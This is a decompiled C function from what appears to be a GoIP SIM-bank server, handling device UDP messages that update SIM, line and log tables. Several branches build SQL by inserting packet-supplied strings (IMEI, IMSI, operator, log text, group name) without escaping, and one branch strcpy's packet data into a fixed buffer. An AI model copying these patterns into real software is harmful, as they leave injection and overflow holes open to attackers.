    sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                   xchanged->cli_addr_len);
    if (sVar1 < 0) {
      WriteToLog("handle_bottom_msg","bottom.c",0x2bd,"send ack: %m");
    }
    goto LAB_08050a1d;
  }
  if ((local_125 == 0xb) || (local_125 == 0xc)) {
                    /* Unresolved local var: uint32_t id@[???]
                       Unresolved local var: uchar type@[???]
                       Unresolved local var: char[512] sql@[???] */
    checkpoint(0,"handle_bottom_msg","bottom.c",0x2c3);
    local_110 = *(int *)(buf + 8);
    local_109 = buf[0xc];
    if (local_109 == '\x01') {
      sprintf((char *)local_369,"update sim set sim_login=\'%d\' where sim_name=\'%d\'",
              (uint)local_125,local_110);
      db_query((char *)local_369);
      if (local_125 == 0xc) {
        sprintf((char *)local_369,"update sim set line_name=\'0\' where sim_name=\'%d\'",local_110);
        db_query((char *)local_369);
      }
    }
    else if (local_109 == '\x02') {
      sprintf((char *)local_369,"update device_line set line_status=\'%d\' where line_name=\'%d\'",
              (uint)local_125,local_110);
      db_query((char *)local_369);
      if (local_125 == 0xc) {
        sprintf((char *)local_369,"update device_line set gsm_status=\'0\' where line_name=\'%d\'",
                local_110);
        db_query((char *)local_369);
        sprintf((char *)local_369,"update sim set line_name=\'0\' where line_name=\'%d\'",local_110)
        ;
        db_query((char *)local_369);
      }
    }
    sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                   xchanged->cli_addr_len);
    if (sVar1 < 0) {
      WriteToLog("handle_bottom_msg","bottom.c",0x2da,"send ack: %m");
    }
    goto LAB_08050a1d;
  }
  if ((((local_125 == 0x14) || (local_125 == 0x15)) || (local_125 == 0x1e)) || (local_125 == 0x1f))
  {
                    /* Unresolved local var: uint32_t id@[???]
                       Unresolved local var: uchar type@[???]
                       Unresolved local var: char[512] sql@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
    checkpoint(0,"handle_bottom_msg","bottom.c",0x2e3);
    local_108 = *(int *)(buf + 8);
    local_101 = buf[0xc];
    if ((local_125 == 0x14) || (local_125 == 0x15)) {
      sprintf((char *)local_369,"update device_line set line_status=\'%d\' where line_name=\'%d\'",
              (uint)local_125,local_108);
      db_query((char *)local_369);
    }
    else if ((local_125 == 0x1e) || (local_125 == 0x1f)) {
      if (local_125 == 0x1e) {
        sprintf((char *)local_369,
                "select gsm_status from device_line where line_name=\'%d\' and gsm_status=\'%d\'",
                local_108,0x1f);
        local_100 = db_query_store_result((char *)local_369);
        local_fc = db_fetch_row(local_100);
        if (local_fc != (DB_ROW)0x0) {
          sprintf((char *)local_369,
                  "insert into logs (team_id, sim_name, line_name,log, type) select goip_team_id,sim_name,sim.line_name,\'GSM LOGUT from LOGIN\',8 from sim left join device_line on sim.line_name=device_line.line_name where sim.line_name=\'%d\'"
                  ,local_108);
          db_query((char *)local_369);
          tVar2 = time((time_t *)0x0);
          sprintf((char *)local_369,"update sim set logout_time=\'%d\' where line_name=\'%d\'",tVar2
                  ,local_108);
          db_query((char *)local_369);
        }
        if (local_100 != (DB_RES *)0x0) {
          db_free_result(local_100);
        }
        local_100 = (DB_RES *)0x0;
      }
      sprintf((char *)local_369,"update device_line set gsm_status=\'%d\' where line_name=\'%d\'",
              (uint)local_125,local_108);
      db_query((char *)local_369);
    }
    sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                   xchanged->cli_addr_len);
    if (sVar1 < 0) {
      WriteToLog("handle_bottom_msg","bottom.c",0x301,"send ack: %m");
    }
    goto LAB_08050a1d;
  }
  if (local_125 == 0x3c) {
                    /* Unresolved local var: uint32_t sid@[???]
                       Unresolved local var: int remain_time@[???]
                       Unresolved local var: int p_r_time@[???]
                       Unresolved local var: int p_r_count@[???]
                       Unresolved local var: int r_no_ring_count@[???]
                       Unresolved local var: int r_no_answer_count@[???]
                       Unresolved local var: int r_short_call_count@[???]
                       Unresolved local var: char[512] sql@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
    checkpoint(0,"handle_bottom_msg","bottom.c",0x312);
    local_f8 = *(int *)(buf + 8);
    local_f4 = *(int *)(buf + 0xc);
    local_f0 = *(int *)(buf + 0x10);
    local_ec = *(int *)(buf + 0x14);
    local_e8 = *(undefined4 *)(buf + 0x18);
    local_e4 = *(undefined4 *)(buf + 0x1c);
    local_e0 = *(undefined4 *)(buf + 0x20);
    dlog(0,"handle_bottom_msg","bottom.c",0x322,
         "sid:%d no_ring_remain=\'%d\',no_answer_remain=\'%d\',short_call_remain=\'%d\'",local_f8,
         local_e8,local_e4,local_e0);
    sprintf((char *)local_369,
            "select remain_time,month_remain_time,period_time_remain,period_count_remain from sim where sim_name=\'%d\' and (remain_time!=\'%d\' or period_time_remain !=\'%d\' or period_count_remain!=\'%d\')"
            ,local_f8,local_f4,local_f0,local_ec);
    local_dc = db_query_store_result((char *)local_369);
    local_d8 = db_fetch_row(local_dc);
    if (local_d8 != (DB_ROW)0x0) {
                    /* Unresolved local var: int old_month_remain_time@[???]
                       Unresolved local var: int month_remain_time@[???] */
      local_d4 = atoi(local_d8[1]);
      sprintf((char *)local_369,
              "insert into logs set sim_name=\'%d\', log=\'remain_t %s to %d, period_t %s to %d, period_c %s to %d\'"
              ,local_f8,*local_d8,local_f4,local_d8[2],local_f0,local_d8[3],local_ec);
      db_query((char *)local_369);
    }
    if (local_dc != (DB_RES *)0x0) {
      db_free_result(local_dc);
    }
    sprintf((char *)local_369,
            "update sim set remain_time=\'%d\',period_time_remain=\'%d\',period_count_remain=\'%d\' where sim_name=\'%d\'"
            ,local_f4,local_f0,local_ec,local_f8);
    db_query((char *)local_369);
    sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                   xchanged->cli_addr_len);
    if (sVar1 < 0) {
      WriteToLog("handle_bottom_msg","bottom.c",0x33a,"send ack: %m");
    }
    sprintf((char *)local_369,
            "select 4 as type,sim_name,dev_disable,month_remain_time,count_remain,no_connected_remain,count_limit from sim where sim_name=\'%d\'"
            ,local_f8);
    local_dc = db_query_store_result((char *)local_369);
    if ((local_dc != (DB_RES *)0x0) && (local_d8 = db_fetch_row(local_dc), local_d8 != (DB_ROW)0x0))
    {
      iVar3 = atoi(local_d8[2]);
      if (iVar3 == 1) {
        sendto_from_row(xchanged,local_d8);
      }
      if (((local_f4 == 0) || (iVar3 = atoi(local_d8[4]), iVar3 == 0)) ||
         (iVar3 = atoi(local_d8[5]), iVar3 == 0)) {
        add_auto_reset_remain(xchanged,local_f8);
      }
    }
    if (local_dc != (DB_RES *)0x0) {
      db_free_result(local_dc);
    }
    goto LAB_08050a1d;
  }
  if (local_125 == 0x3d) {
                    /* Unresolved local var: uint32_t sid@[???]
                       Unresolved local var: int remain_sms@[???]
                       Unresolved local var: int period_remain_sms@[???]
                       Unresolved local var: char[512] sql@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
    checkpoint(0,"handle_bottom_msg","bottom.c",0x34b);
    local_cc = *(int *)(buf + 8);
    local_c8 = *(int *)(buf + 0xc);
    local_c4 = *(int *)(buf + 0x10);
    dlog(0,"handle_bottom_msg","bottom.c",0x352,"sid:%d remain_sms=\'%d\',period_remain_sms=\'%d\'",
         local_cc,local_c8,local_c4);
    sprintf((char *)local_369,
            "select remain_sms from sim where sim_name=\'%d\' and remain_sms!=\'%d\'",local_cc,
            local_c8);
    local_c0 = db_query_store_result((char *)local_369);
    local_bc = db_fetch_row(local_c0);
    if (local_bc != (DB_ROW)0x0) {
      sprintf((char *)local_369,"insert into logs set sim_name=\'%d\', log=\'remain_sms %s to %d\'",
              local_cc,*local_bc,local_c8);
      db_query((char *)local_369);
    }
    if (local_c0 != (DB_RES *)0x0) {
      db_free_result(local_c0);
    }
    sprintf((char *)local_369,
            "update sim set remain_sms=\'%d\',period_remain_sms=\'%d\' where sim_name=\'%d\'",
            local_c8,local_c4,local_cc);
    db_query((char *)local_369);
    sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                   xchanged->cli_addr_len);
    if (sVar1 < 0) {
      WriteToLog("handle_bottom_msg","bottom.c",0x35c,"send ack: %m");
    }
    if (local_c8 == 0) {
      add_auto_reset_remain(xchanged,local_cc);
    }
    goto LAB_08050a1d;
  }
  if (local_125 != 0x5b) {
    if (local_125 == 0x5c) {
                    /* Unresolved local var: uint32_t m_id@[???]
                       Unresolved local var: char[512] sql@[???] */
      local_4c = *(int *)(buf + 8);
      sprintf((char *)local_369,"update device_line set imei=\'%s\' where line_name=\'%d\'",
              (char *)(buf + 0xc),local_4c);
      db_query((char *)local_369);
      sprintf((char *)local_369,"update sim set last_imei=\'%s\' where line_name=\'%d\'",
              (char *)(buf + 0xc),local_4c);
      db_query((char *)local_369);
      sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                     xchanged->cli_addr_len);
      if (sVar1 < 0) {
        WriteToLog("handle_bottom_msg","bottom.c",0x4e3,"send ack: %m");
      }
    }
    else if (local_125 == 0x5e) {
                    /* Unresolved local var: uint32_t s_id@[???]
                       Unresolved local var: char[512] sql@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
      local_48 = *(int *)(buf + 8);
      for (buf = buf + 0xc; *buf == ' '; buf = buf + 1) {
      }
      local_44 = db_query_store_result
                           ("select id,imsi,month_remain_time,month_limit_time from sim where sim_name=\'%d\'"
                            ,local_48);
      if ((local_44 != (DB_RES *)0x0) &&
         (local_40 = db_fetch_row(local_44), local_40 != (DB_ROW)0x0)) {
                    /* Unresolved local var: int month_remain_time@[???]
                       Unresolved local var: int month_limit_time@[???] */
        local_3c = atoi(local_40[2]);
        local_38 = atoi(local_40[3]);
        iVar3 = strcmp((char *)buf,local_40[1]);
        if (iVar3 != 0) {
          puVar13 = buf;
          db_query("insert into logs set sim_name=\'%d\', log=\'IMSI %s to %s\'",local_48,
                   local_40[1],buf);
          if (local_3c == local_38) {
            db_query("update sim set imsi=\'%s\' where sim_name=\'%d\'",buf,local_48,puVar13);
          }
          else {
            db_query("insert into logs set sim_name=\'%d\', log=\'month remain_time %dS to %dS\'",
                     local_48,local_3c,local_38);
            db_query("update sim set imsi=\'%s\',month_remain_time=if(month_limit_time=-1, -1, month_limit_time*60),month_last_reset_time=now() where sim_name=\'%d\'"
                     ,buf,local_48);
          }
        }
      }
      if (local_44 != (DB_RES *)0x0) {
        db_free_result(local_44);
      }
      sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                     xchanged->cli_addr_len);
      if (sVar1 < 0) {
        WriteToLog("handle_bottom_msg","bottom.c",0x4fc,"send ack: %m");
      }
      check_imei_imsi2(local_48,(char *)buf);
    }
    else if (local_125 == 0x5d) {
                    /* Unresolved local var: uint32_t m_id@[???]
                       Unresolved local var: char[512] sql@[???] */
      local_34 = *(int *)(buf + 8);
      sprintf((char *)local_369,"update device_line set sms_client_id=\'%s\' where line_name=\'%d\'"
              ,(char *)(buf + 0xc),local_34);
      db_query((char *)local_369);
      sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                     xchanged->cli_addr_len);
      if (sVar1 < 0) {
        WriteToLog("handle_bottom_msg","bottom.c",0x507,"send ack: %m");
      }
    }
    else if (local_125 == 0x2a) {
                    /* Unresolved local var: uint32_t id@[???]
                       Unresolved local var: char[512] sql@[???]
                       Unresolved local var: uchar type@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
      local_144 = *(int *)(buf + 8);
      local_2d = buf[0xc];
      if (local_2d == '\x01') {
        sprintf((char *)local_369,
                "update sim set no_ring_remain=0,no_answer_remain=0,short_call_remain=0,remain_time=time_limit,count_remain=count_limit,no_connected_remain=no_connected_limit,month_remain_time=if(month_limit_time=-1, -1, month_limit_time*60), dev_disable=\'0\' where sim_name=\'%d\'"
                ,local_144);
        db_query((char *)local_369);
        sprintf((char *)local_369,
                "select 1 as type,sim_name,sim_team_id,password,0,imei,remain_time,time_unit,imei_mode,no_ring_limit,no_answer_limit,short_call_limit,short_time,imsi,last_imei,remain_sms from sim left join sim_bank on sim.bank_name=sim_bank.name where sim_name=\'%d\'"
                ,local_144);
        local_2c = db_query_store_result((char *)local_369);
        if ((local_2c != (DB_RES *)0x0) &&
           (local_28 = db_fetch_row(local_2c), local_28 != (DB_ROW)0x0)) {
                    /* Unresolved local var: uint32_t checksum@[???]
                       Unresolved local var: uchar action@[???] */
          local_148 = 0x56781234;
          local_149 = 'I';
          sendto_from_row(xchanged,local_28);
          *(undefined4 *)xchanged->sendbuf = local_148;
          xchanged->sendbuf[4] = local_149;
          *(int *)(xchanged->sendbuf + 8) = local_144;
          xchanged->sendlen = 0xc;
          sendto_cli(xchanged);
        }
        if (local_2c != (DB_RES *)0x0) {
          db_free_result(local_2c);
        }
        local_2c = (DB_RES *)0x0;
        sprintf((char *)local_369,
                "insert into logs set sim_name=\'%d\', log=\'auto enable and reset all limit\'",
                local_144);
        db_query((char *)local_369);
      }
      else {
        sprintf((char *)local_369,"update device_line set dev_disable=\'0\' where line_name=\'%d\'",
                local_144);
        db_query((char *)local_369);
      }
      sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                     xchanged->cli_addr_len);
      if (sVar1 < 0) {
        WriteToLog("handle_bottom_msg","bottom.c",0x52e,"send ack: %m");
      }
    }
    else {
      bVar11 = false;
      bVar12 = true;
      iVar3 = len;
      pcVar4 = xchanged->sendbuf;
      pbVar5 = local_120;
      do {
        if (iVar3 == 0) break;
        iVar3 = iVar3 + -1;
        bVar11 = (byte)*pcVar4 < *pbVar5;
        bVar12 = *pcVar4 == *pbVar5;
        pcVar4 = pcVar4 + 1;
        pbVar5 = pbVar5 + 1;
      } while (bVar12);
      if (((!bVar11 && !bVar12) == bVar11) || (local_125 == 0x46)) {
                    /* Unresolved local var: DB_ROW row@[???] */
        stop_timer(xchanged->resend_timer);
        if ((0 < xchanged->init_step) && (xchanged->init_step < 8)) {
          local_24 = db_fetch_row(xchanged->res);
          if (local_24 == (DB_ROW)0x0) {
            checkpoint(0,"handle_bottom_msg","bottom.c",0x53a);
            if (xchanged->res != (DB_RES *)0x0) {
              db_free_result(xchanged->res);
            }
            xchanged->res = (DB_RES *)0x0;
            sendto_init(xchanged);
          }
          else {
            checkpoint(0,"handle_bottom_msg","bottom.c",0x536);
            sendto_from_row(xchanged,local_24);
          }
        }
        if ((xchanged->phpflag != 0) || (local_125 == 0x46)) {
          if (local_125 == 0x46) {
                    /* Unresolved local var: uint32_t id@[???]
                       Unresolved local var: uint32_t delay@[???]
                       Unresolved local var: char type@[???]
                       Unresolved local var: char sent@[???]
                       Unresolved local var: char recv@[???]
                       Unresolved local var: char lost@[???]
                       Unresolved local var: char bad@[???]
                       Unresolved local var: char dup@[???]
                       Unresolved local var: char[512] sql@[???] */
            local_20 = *(undefined4 *)(buf + 8);
            local_16 = buf[0xc];
            local_15 = buf[0xd];
            local_14 = buf[0xe];
            local_13 = buf[0xf];
            local_12 = buf[0x10];
            local_11 = buf[0x11];
            local_1c = *(undefined4 *)(buf + 0x14);
            dlog(0,"handle_bottom_msg","bottom.c",0x557,"netc: %d,%d,%d,%d,%d,%d,%d,%d",local_20,
                 (int)(char)local_16,(int)(char)local_15,(int)(char)local_14,(int)(char)local_13,
                 (int)(char)local_12,(int)(char)local_11,local_1c);
          }
          sendto_php(xchanged,(char *)local_120,len);
        }
      }
    }
    goto LAB_08050a1d;
  }
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: uint32_t s_id@[???]
                       Unresolved local var: uint32_t m_id@[???]
                       Unresolved local var: uint16_t g_id@[???]
                       Unresolved local var: char[128] log@[???]
                       Unresolved local var: char[4096] sql@[???] */
  local_aa = *(ushort *)(buf + 6);
  local_b0 = *(int *)(buf + 8);
  local_134 = *(uint32_t *)(buf + 0xc);
  uVar8 = (uint32_t *)0xfffffffb < buf + 0xc;
  uVar10 = buf + 0x10 == (uchar *)0x0;
  strncpy((char *)local_369,(char *)(buf + 0x10),0x80);
  iVar3 = 9;
  pbVar5 = local_369;
  pbVar7 = (byte *)"call done";
  do {
    if (iVar3 == 0) break;
    iVar3 = iVar3 + -1;
    uVar8 = *pbVar5 < *pbVar7;
    uVar10 = *pbVar5 == *pbVar7;
    pbVar5 = pbVar5 + 1;
    pbVar7 = pbVar7 + 1;
  } while ((bool)uVar10);
  if (((!(bool)uVar8 && !(bool)uVar10) == (bool)uVar8) &&
     (handle_bottom_msg::last_call_done_m_id == local_134)) {
    dlog(0,"handle_bottom_msg","bottom.c",0x370,"dup call done!!! sim id:%d, goip id:%d",local_b0,
         local_134);
    sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                   xchanged->cli_addr_len);
    if (sVar1 < 0) {
      WriteToLog("handle_bottom_msg","bottom.c",0x371,"send ack: %m");
      return;
    }
    return;
  }
  uVar10 = false;
  uVar8 = 0;
  if (disable_log == 0) {
    iVar3 = 3;
    bVar11 = true;
    pbVar5 = local_369;
    pbVar7 = &DAT_0805cf97;
    do {
      bVar12 = (bool)uVar10;
      if (iVar3 == 0) break;
      iVar3 = iVar3 + -1;
      uVar10 = *pbVar5 < *pbVar7;
      bVar11 = *pbVar5 == *pbVar7;
      pbVar5 = pbVar5 + 1;
      pbVar7 = pbVar7 + 1;
      bVar12 = (bool)uVar10;
    } while (bVar11);
    uVar10 = false;
    uVar8 = (!bVar12 && !bVar11) == bVar12;
    if (!(bool)uVar8) {
      iVar3 = 5;
      pbVar5 = local_369;
      pbVar7 = (byte *)"call ";
      do {
        if (iVar3 == 0) break;
        iVar3 = iVar3 + -1;
        uVar10 = *pbVar5 < *pbVar7;
        uVar8 = *pbVar5 == *pbVar7;
        pbVar5 = pbVar5 + 1;
        pbVar7 = pbVar7 + 1;
      } while ((bool)uVar8);
      bVar11 = false;
      if ((!(bool)uVar10 && !(bool)uVar8) == (bool)uVar10) {
LAB_0804e38c:
        uVar10 = enable_call_log == 0;
        uVar8 = enable_call_log == 1;
        if (!(bool)uVar8) goto LAB_0804e3e3;
      }
      else {
        iVar3 = 0xc;
        bVar12 = false;
        pbVar5 = local_369;
        pbVar7 = (byte *)"DISCNT CAUSE";
        do {
          if (iVar3 == 0) break;
          iVar3 = iVar3 + -1;
          bVar11 = *pbVar5 < *pbVar7;
          bVar12 = *pbVar5 == *pbVar7;
          pbVar5 = pbVar5 + 1;
          pbVar7 = pbVar7 + 1;
        } while (bVar12);
        uVar10 = false;
        uVar8 = false;
        if ((!bVar11 && !bVar12) == bVar11) goto LAB_0804e38c;
      }
      sprintf(local_1369,
              "insert into logs set team_id=\'%d\', sim_name=\'%d\', line_name=\'%d\',log=\'%s\'",
              (uint)local_aa,local_b0,local_134,(char *)local_369);
      db_query2(local_1369);
    }
  }
LAB_0804e3e3:
  memset(local_1369,0,0x1000);
  iVar3 = 0xd;
  pbVar5 = local_369;
  pbVar7 = (byte *)"channel bind";
  do {
    if (iVar3 == 0) break;
    iVar3 = iVar3 + -1;
    uVar10 = *pbVar5 < *pbVar7;
    uVar8 = *pbVar5 == *pbVar7;
    pbVar5 = pbVar5 + 1;
    pbVar7 = pbVar7 + 1;
  } while ((bool)uVar8);
  bVar11 = false;
  bVar12 = (!(bool)uVar10 && !(bool)uVar8) == (bool)uVar10;
  if (bVar12) {
    sprintf(local_1369,"update sim set line_name=\'0\' where line_name=\'%d\'",local_134);
    db_query(local_1369);
    tVar2 = time((time_t *)0x0);
    sprintf(local_1369,
            "update sim set line_name=\'%d\',logout_time=\'%d\',s_no_connect_call_c=0 where sim_name=\'%d\'"
            ,local_134,tVar2,local_b0);
    db_query(local_1369);
    local_1369[0] = '\0';
    if (local_b0 != 0) {
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
      sprintf(local_1369,"select count_limit_no_connect from sim where sim_name=\'%d\'",local_b0);
      local_a8 = db_query_store_result(local_1369);
      if ((local_a8 != (DB_RES *)0x0) &&
         (local_a4 = db_fetch_row(local_a8), local_a4 != (DB_ROW)0x0)) {
                    /* Unresolved local var: int call_count_no_connect@[???] */
        local_138 = atoi(*local_a4);
        local_125 = 0x52;
        dlog(0,"handle_bottom_msg","bottom.c",0x392,
             "set call_count_no_connect, sid:%d, call_count_no_connect:%d",local_b0,local_138);
        *(int *)xchanged->sendbuf = local_124;
        xchanged->sendbuf[4] = local_125;
        *(uint32_t *)(xchanged->sendbuf + 8) = local_134;
        *(int *)(xchanged->sendbuf + 0xc) = local_138;
        xchanged->sendlen = 0x10;
        sendto_cli(xchanged);
      }
      if (local_a8 != (DB_RES *)0x0) {
        db_free_result(local_a8);
      }
      local_a8 = (DB_RES *)0x0;
      local_1369[0] = '\0';
    }
  }
  else {
    iVar3 = 0xf;
    pbVar5 = local_369;
    pbVar7 = (byte *)"channel unbind";
    do {
      if (iVar3 == 0) break;
      iVar3 = iVar3 + -1;
      bVar11 = *pbVar5 < *pbVar7;
      bVar12 = *pbVar5 == *pbVar7;
      pbVar5 = pbVar5 + 1;
      pbVar7 = pbVar7 + 1;
    } while (bVar12);
    bVar9 = false;
    bVar11 = (!bVar11 && !bVar12) == bVar11;
    if (bVar11) {
      sprintf(local_1369,"update sim set line_name=\'0\' where sim_name=\'%d\' or line_name=\'%d\'",
              local_b0,local_134);
    }
    else {
      iVar3 = 0x11;
      pbVar5 = local_369;
      pbVar7 = (byte *)"GoIP Disable SIM";
      do {
        if (iVar3 == 0) break;
        iVar3 = iVar3 + -1;
        bVar9 = *pbVar5 < *pbVar7;
        bVar11 = *pbVar5 == *pbVar7;
        pbVar5 = pbVar5 + 1;
        pbVar7 = pbVar7 + 1;
      } while (bVar11);
      bVar12 = false;
      if ((!bVar9 && !bVar11) == bVar9) {
        sVar1 = sendto(xchanged->sock,local_120,len,0x40,(sockaddr *)&xchanged->cli_addr,
                       xchanged->cli_addr_len);
        if (sVar1 < 0) {
          WriteToLog("handle_bottom_msg","bottom.c",0x3a4,"send ack: %m");
        }
        sprintf(local_1369,"update sim set dev_disable=1 where sim_name=\'%d\'",local_b0);
        db_query(local_1369);
        sprintf(local_1369,
                "select 4 as type,sim_name,dev_disable,month_remain_time from sim where sim_name=\'%d\'"
                ,local_b0);
        local_b8 = db_query_store_result(local_1369);
        if ((local_b8 != (DB_RES *)0x0) &&
           (local_b4 = db_fetch_row(local_b8), local_b4 != (DB_ROW)0x0)) {
          sendto_from_row(xchanged,local_b4);
        }
        if (local_b8 != (DB_RES *)0x0) {
          db_free_result(local_b8);
        }
        local_b8 = (DB_RES *)0x0;
        db_query("insert into logs set team_id=\'%d\', sim_name=\'%d\', line_name=\'%d\',log=\'GoIP Disable SIM\'"
                 ,(uint)local_aa,local_b0,local_134);
        return;
      }
      iVar3 = 7;
      bVar11 = false;
      pbVar5 = local_369;
      pbVar7 = (byte *)"chgroup";
      do {
        if (iVar3 == 0) break;
        iVar3 = iVar3 + -1;
        bVar12 = *pbVar5 < *pbVar7;
        bVar11 = *pbVar5 == *pbVar7;
        pbVar5 = pbVar5 + 1;
        pbVar7 = pbVar7 + 1;
      } while (bVar11);
      bVar9 = false;
      if ((!bVar12 && !bVar11) == bVar12) {
                    /* Unresolved local var: char[32] group_name@[???] */
        strcpy(local_169,&cStack_361);
        local_b8 = db_query_store_result
                             ("select sim_team_id from sim_team where sim_team_name=\'%s\'",
                              local_169);
        if (local_b8 == (DB_RES *)0x0) {
          return;
        }
        local_b4 = db_fetch_row(local_b8);
        if (local_b4 == (DB_ROW)0x0) {
          return;
        }
        db_query("update sim set sim_team_id=\'%s\' where sim_name=\'%d\'",*local_b4,local_b0);
        sprintf(local_1369,
                "select 1 as type,sim_name,sim_team_id,password,0,imei,remain_time,time_unit,imei_mode,no_ring_limit,no_answer_limit,short_call_limit,short_time,imsi,last_imei,remain_sms from sim left join sim_bank on sim.bank_name=sim_bank.name where sim_name=\'%d\'"
                ,local_b0);
        db_free_result(local_b8);
        local_b8 = db_query_store_result(local_1369);
        if (local_b8 == (DB_RES *)0x0) {
          return;
        }
        local_b4 = db_fetch_row(local_b8);
        if (local_b4 == (DB_ROW)0x0) {
          return;
        }
        sendto_from_row(xchanged,local_b4);
        db_free_result(local_b8);
        return;
      }
      iVar3 = 0xf;
      bVar11 = false;
      pbVar5 = local_369;
      pbVar7 = (byte *)"scheduler start";
      do {
        if (iVar3 == 0) break;
        iVar3 = iVar3 + -1;
        bVar9 = *pbVar5 < *pbVar7;
        bVar11 = *pbVar5 == *pbVar7;
        pbVar5 = pbVar5 + 1;
        pbVar7 = pbVar7 + 1;
      } while (bVar11);
      uVar8 = false;
      uVar10 = (!bVar9 && !bVar11) == bVar9;
      if ((bool)uVar10) {
        sprintf(local_1369,"update sim_team set status=\'working\' where sim_team_id=\'%d\'",
                (uint)local_aa);
        db_query(local_1369);
        iVar3 = 0x1c;
        pbVar5 = local_369;
        pbVar7 = (byte *)"scheduler start crycle mode";
        do {
          if (iVar3 == 0) break;
          iVar3 = iVar3 + -1;
          uVar8 = *pbVar5 < *pbVar7;
          uVar10 = *pbVar5 == *pbVar7;
          pbVar5 = pbVar5 + 1;
          pbVar7 = pbVar7 + 1;
        } while ((bool)uVar10);
        if ((!(bool)uVar8 && !(bool)uVar10) == (bool)uVar8) {
          sprintf(local_1369,
                  "update sim_team set next_time=CONCAT(\'scheduler start time:\', now()) where sim_team_id=\'%d\'"
                  ,(uint)local_aa);
        }
      }
      else {
        iVar3 = 0x10;
        pbVar5 = local_369;
        pbVar7 = (byte *)"scheduler sleep";
        do {
          if (iVar3 == 0) break;
          iVar3 = iVar3 + -1;
          uVar8 = *pbVar5 < *pbVar7;
          uVar10 = *pbVar5 == *pbVar7;
          pbVar5 = pbVar5 + 1;
          pbVar7 = pbVar7 + 1;
        } while ((bool)uVar10);
        bVar11 = false;
        bVar12 = (!(bool)uVar8 && !(bool)uVar10) == (bool)uVar8;
        if (bVar12) {
          sprintf(local_1369,"update sim_team set status=\'sleep\' where sim_team_id=\'%d\'",
                  (uint)local_aa);
          db_query(local_1369);
          sprintf(local_1369,
                  "update sim_team set next_time=CONCAT(\'scheduler sleep time:\', now()) where sim_team_id=\'%d\'"
                  ,(uint)local_aa);
        }
        else {
          iVar3 = 0x14;
          pbVar5 = local_369;
          pbVar7 = (byte *)"smb_scheduler start";
          do {
            if (iVar3 == 0) break;
            iVar3 = iVar3 + -1;
            bVar11 = *pbVar5 < *pbVar7;
            bVar12 = *pbVar5 == *pbVar7;
            pbVar5 = pbVar5 + 1;
            pbVar7 = pbVar7 + 1;
          } while (bVar12);
          bVar9 = false;
          bVar11 = (!bVar11 && !bVar12) == bVar11;
          if (!bVar11) {
            iVar3 = 8;
            pbVar5 = local_369;
            pbVar7 = (byte *)"schedule";
            do {
              if (iVar3 == 0) break;
              iVar3 = iVar3 + -1;
              bVar9 = *pbVar5 < *pbVar7;
              bVar11 = *pbVar5 == *pbVar7;
              pbVar5 = pbVar5 + 1;
              pbVar7 = pbVar7 + 1;
            } while (bVar11);
            bVar12 = false;
            bVar11 = (!bVar9 && !bVar11) == bVar9;
            if (!bVar11) {
              iVar3 = 0xc;
              pbVar5 = local_369;
              pbVar7 = (byte *)"next schedule";
              do {
                if (iVar3 == 0) break;
                iVar3 = iVar3 + -1;
                bVar12 = *pbVar5 < *pbVar7;
                bVar11 = *pbVar5 == *pbVar7;
                pbVar5 = pbVar5 + 1;
                pbVar7 = pbVar7 + 1;
              } while (bVar11);
              bVar9 = false;
              bVar11 = (!bVar12 && !bVar11) == bVar12;
              if (!bVar11) {
                iVar3 = 3;
                pbVar5 = local_369;
                pbVar7 = &DAT_0805cf97;
                do {
                  if (iVar3 == 0) break;
                  iVar3 = iVar3 + -1;
                  bVar9 = *pbVar5 < *pbVar7;
                  bVar11 = *pbVar5 == *pbVar7;
                  pbVar5 = pbVar5 + 1;
                  pbVar7 = pbVar7 + 1;
                } while (bVar11);
                bVar12 = false;
                bVar11 = (!bVar9 && !bVar11) == bVar9;
                if (bVar11) {
                    /* Unresolved local var: int csq@[???] */
                  local_a0 = atoi(&cStack_365);
                  sprintf(local_1369,"update device_line set csq=\'%d\' where line_name=\'%d\'",
                          local_a0,local_134);
                }
                else {
                  iVar3 = 8;
                  pbVar5 = local_369;
                  pbVar7 = (byte *)"operator";
                  do {
                    if (iVar3 == 0) break;
                    iVar3 = iVar3 + -1;
                    bVar12 = *pbVar5 < *pbVar7;
                    bVar11 = *pbVar5 == *pbVar7;
                    pbVar5 = pbVar5 + 1;
                    pbVar7 = pbVar7 + 1;
                  } while (bVar11);
                  bVar9 = false;
                  bVar11 = (!bVar12 && !bVar11) == bVar12;
                  if (bVar11) {
                    sprintf(local_1369,"update device_line set oper=\'%s\' where line_name=\'%d\'",
                            &cStack_360,local_134);
                  }
                  else {
                    iVar3 = 9;
                    pbVar5 = local_369;
                    pbVar7 = (byte *)"SIM sleep";
                    do {
                      if (iVar3 == 0) break;
                      iVar3 = iVar3 + -1;
                      bVar9 = *pbVar5 < *pbVar7;
                      bVar11 = *pbVar5 == *pbVar7;
                      pbVar5 = pbVar5 + 1;
                      pbVar7 = pbVar7 + 1;
                    } while (bVar11);
                    bVar12 = false;
                    bVar11 = (!bVar9 && !bVar11) == bVar9;
                    if (bVar11) {
